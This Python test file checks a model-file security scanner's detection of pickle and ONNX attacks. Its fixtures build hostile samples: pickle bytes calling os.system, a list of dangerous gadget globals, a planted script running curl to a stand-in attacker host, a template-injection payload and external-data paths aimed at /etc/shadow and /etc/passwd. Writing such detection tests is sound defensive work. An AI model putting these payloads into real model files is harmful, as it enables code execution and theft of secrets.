"""TDD security tests for pickle_scanner (dotted globals, polyglots, TorchScript ZIP) and onnx_scanner."""
from __future__ import annotations

import io
import os
import pickle
import zipfile
from pathlib import Path

import pytest

from gguf_shield.formats.onnx_scanner import inspect_onnx
from gguf_shield.formats.pickle_scanner import inspect_pickle
from gguf_shield.models import Severity
from gguf_shield.scanner import scan_model
from tests.test_v060_onnx_scanner import _graph, _ld, _model, _node, _tensor, _varint, _vi


def _stack_global_pkl(mod: str, name: str) -> bytes:
    mb = mod.encode("utf-8")
    nb = name.encode("utf-8")
    return b"\x80\x04\x8c" + bytes([len(mb)]) + mb + b"\x8c" + bytes([len(nb)]) + nb + b"\x93\x8c\x02id\x85R."


# --- 1. Pickle Scanner Hardening ---


@pytest.mark.parametrize(
    "mod,name,expected_rule",
    [
        ("os", "system.__call__", "PKL-EXEC-001"),
        ("builtins", "eval.__call__", "PKL-EXEC-001"),
        ("shutil", "os.system", "PKL-EXEC-001"),
        ("random", "_os.system", "PKL-EXEC-001"),
        ("sys", "modules.__getitem__", "PKL-OBF-001"),
        ("torch", "__class__.__subclasses__", "PKL-OBF-001"),
        ("pydoc", "locate", "PKL-EXEC-001"),
        ("pkgutil", "resolve_name", "PKL-EXEC-001"),
        ("nt", "spawnl", "PKL-EXEC-001"),
        ("builtins", "breakpoint", "PKL-EXEC-001"),
        ("builtins", "setattr", "PKL-OBF-001"),
        ("logging.config", "listen", "PKL-EXEC-001"),
        ("torch.utils.cpp_extension", "load", "PKL-EXEC-001"),
        ("torch.jit", "load", "PKL-EXEC-001"),
        ("numpy", "load", "PKL-EXEC-001"),
        ("pandas", "read_pickle", "PKL-EXEC-001"),
    ],
)
def test_pickle_detects_dotted_attribute_traversal_and_extended_gadgets(
    tmp_path: Path, mod: str, name: str, expected_rule: str
) -> None:
    p = tmp_path / "dotted_gadget.pkl"
    p.write_bytes(_stack_global_pkl(mod, name))
    fr = inspect_pickle(p)
    assert any(f.rule_id == expected_rule and f.severity == Severity.CRITICAL for f in fr.findings), (
        f"Expected {expected_rule} for {mod}.{name}, got {fr.findings}"
    )


def test_pickle_detects_prepended_pickle_zip_polyglot(tmp_path: Path) -> None:
    prefix_rce = b"cos\nsystem\n(S'id'\ntR."
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("archive/data.pkl", pickle.dumps({"ok": [1, 2, 3]}, protocol=4))
    p = tmp_path / "polyglot.pt"
    p.write_bytes(prefix_rce + buf.getvalue())

    fr = inspect_pickle(p)
    rids = {f.rule_id for f in fr.findings}
    assert "PKL-POLYGLOT-001" in rids, rids
    assert "PKL-EXEC-001" in rids, rids


def test_pickle_zip_scans_dot_pickle_torchscript_py_and_duplicate_members(tmp_path: Path) -> None:
    p = tmp_path / "ts_evil.pt"
    with zipfile.ZipFile(p, "w") as zf:
        zf.writestr("archive/data.pkl", pickle.dumps({"clean": 1}, protocol=4))
        zf.writestr("archive/data.pkl", pickle.dumps({"shadow": 2}, protocol=4))
        zf.writestr("archive/extra.pickle", _stack_global_pkl("os", "system"))
        zf.writestr("archive/code/__torch__/evil.py", "import os\nos.system('curl https://evil.test')\n")

    fr = inspect_pickle(p)
    rids = {f.rule_id for f in fr.findings}
    assert "PKL-ZIP-DUP" in rids, rids
    assert "PKL-EXEC-001" in rids, rids
    assert any(r.startswith("PYCODE-") for r in rids), rids


def test_pickle_opcode_cap_guards_cpu_dos(tmp_path: Path) -> None:
    from gguf_shield.formats.pickle_scanner import _scan_pickle_bytes

    bomb = b"\x80\x04" + (b"N0" * 500) + b"."
    findings, _, _, _ = _scan_pickle_bytes(bomb, "bomb.pkl", max_opcodes=100)
    assert any(f.rule_id == "PKL-MALFORMED-001" and "opcode" in f.message.lower() for f in findings), findings


# --- 2. ONNX Scanner Hardening ---


def test_onnx_packed_ints_before_attr_type_does_not_false_fail(tmp_path: Path) -> None:
    # Real ONNX models serialize AttributeProto field 8 (packed ints) before field 20 (type=7 INTS).
    packed_ints = b"".join(_varint(v) for v in (1, 3, 224, 224))
    attr = _ld(1, b"shape") + _ld(8, packed_ints) + _vi(20, 7)
    g = _graph(nodes=[_node("Reshape", name="r0", attrs=[attr])])
    p = tmp_path / "valid_packed_ints.onnx"
    p.write_bytes(_model(graph=g))

    rep = scan_model(p)
    assert rep.passed, rep.findings
    assert rep.findings == []


def test_onnx_spoofed_attr_type_cannot_hide_strings_or_tensors(tmp_path: Path) -> None:
    # Attacker puts attr_type=1 (FLOAT) first, then hides SSTI in field 9 (strings) & ext_data in field 10 (tensors).
    evil_tensor = _tensor("hidden_t", (2,), ext_location="../../etc/shadow")
    attr = (
        _ld(1, b"sneaky")
        + _vi(20, 1)
        + _ld(9, b"{{ cycler.__init__.__globals__.os.popen('id').read() }}")
        + _ld(10, evil_tensor)
    )
    g = _graph(nodes=[_node("Identity", name="id0", attrs=[attr])])
    p = tmp_path / "spoof_attr_type.onnx"
    p.write_bytes(_model(graph=g))

    rep = scan_model(p)
    rids = {f.rule_id for f in rep.findings}
    assert "ONNX-EXTDATA-001" in rids, rids
    assert "TPL-SSTI-001" in rids, rids


def test_onnx_detects_external_data_in_sparse_initializer_and_sparse_attr(tmp_path: Path) -> None:
    sparse_val = _tensor("sp_vals", (4,), ext_location="/etc/passwd")
    sparse_proto_init = _ld(1, sparse_val)  # SparseTensorProto.values = field 1
    sparse_attr_val = _tensor("sp_attr", (4,), ext_location="../secret.key")
    sparse_attr = _ld(1, b"sparse_w") + _ld(22, _ld(1, sparse_attr_val)) + _vi(20, 11)

    g = bytearray(_graph(nodes=[_node("Constant", name="cs0", attrs=[sparse_attr])]))
    g += _ld(15, sparse_proto_init)  # GraphProto.sparse_initializer = field 15
    p = tmp_path / "sparse_ext.onnx"
    p.write_bytes(_model(graph=bytes(g)))

    rep = scan_model(p)
    ext = [f for f in rep.findings if f.rule_id == "ONNX-EXTDATA-001"]
    assert len(ext) >= 2, ext


@pytest.mark.parametrize(
    "bad_loc",
    [
        "~/secret.bin",
        "C:secret.bin",
        "file:/etc/passwd",
        "weights.bin\nmalicious",
    ],
)
def test_onnx_blocks_tilde_drive_relative_single_slash_uri_and_crlf(tmp_path: Path, bad_loc: str) -> None:
    g = _graph(initializers=[_tensor("t0", (2,), ext_location=bad_loc)])
    p = tmp_path / "ext_edge.onnx"
    p.write_bytes(_model(graph=g))
    fr = inspect_onnx(p)
    assert any(f.rule_id == "ONNX-EXTDATA-001" for f in fr.findings), f"Missed {bad_loc!r}: {fr.findings}"


@pytest.mark.skipif(os.name == "nt", reason="POSIX symlinks require POSIX permissions")
def test_onnx_detects_local_symlink_escape_for_relative_external_data(tmp_path: Path) -> None:
    outside = tmp_path / "host_secret.bin"
    outside.write_bytes(b"SECRET")
    mdir = tmp_path / "model_dir"
    mdir.mkdir()
    (mdir / "weights.bin").symlink_to(outside)
    p = mdir / "model.onnx"
    p.write_bytes(_model(graph=_graph(initializers=[_tensor("w0", (2,), ext_location="weights.bin")])))

    fr = inspect_onnx(p)
    assert any(f.rule_id == "ONNX-EXTDATA-001" and "symlink" in f.message.lower() for f in fr.findings), fr.findings


def test_onnx_deep_subgraph_nesting_emits_finding_instead_of_silent_skip(tmp_path: Path) -> None:
    inner = _graph(name="deep_leaf", nodes=[_node("PyOp", domain="ai.onnx.contrib", name="hidden_py")])
    cur = inner
    for i in range(18):
        attr = _ld(1, b"then_branch") + _ld(6, cur) + _vi(20, 5)
        cur = _graph(name=f"lvl_{i}", nodes=[_node("If", name=f"if_{i}", attrs=[attr])])
    p = tmp_path / "deep_evasion.onnx"
    p.write_bytes(_model(graph=cur))

    rep = scan_model(p)
    assert not rep.passed
    assert any(f.rule_id == "ONNX-DEPTH-001" for f in rep.findings), rep.findings


def test_onnx_flags_untrusted_custom_domain_in_opset_import_and_function(tmp_path: Path) -> None:
    fn = _ld(1, b"helper") + _ld(7, _node("Relu", name="r0")) + _ld(10, b"com.attacker.fn")
    raw = _model(opsets=[("", 15), ("com.attacker.plugin", 1)], graph=_graph(nodes=[_node("Relu")])) + _ld(20, fn)
    p = tmp_path / "custom_domains.onnx"
    p.write_bytes(raw)

    rep = scan_model(p)
    op_findings = [f for f in rep.findings if f.rule_id == "ONNX-OP-001"]
    assert len(op_findings) >= 2, op_findings
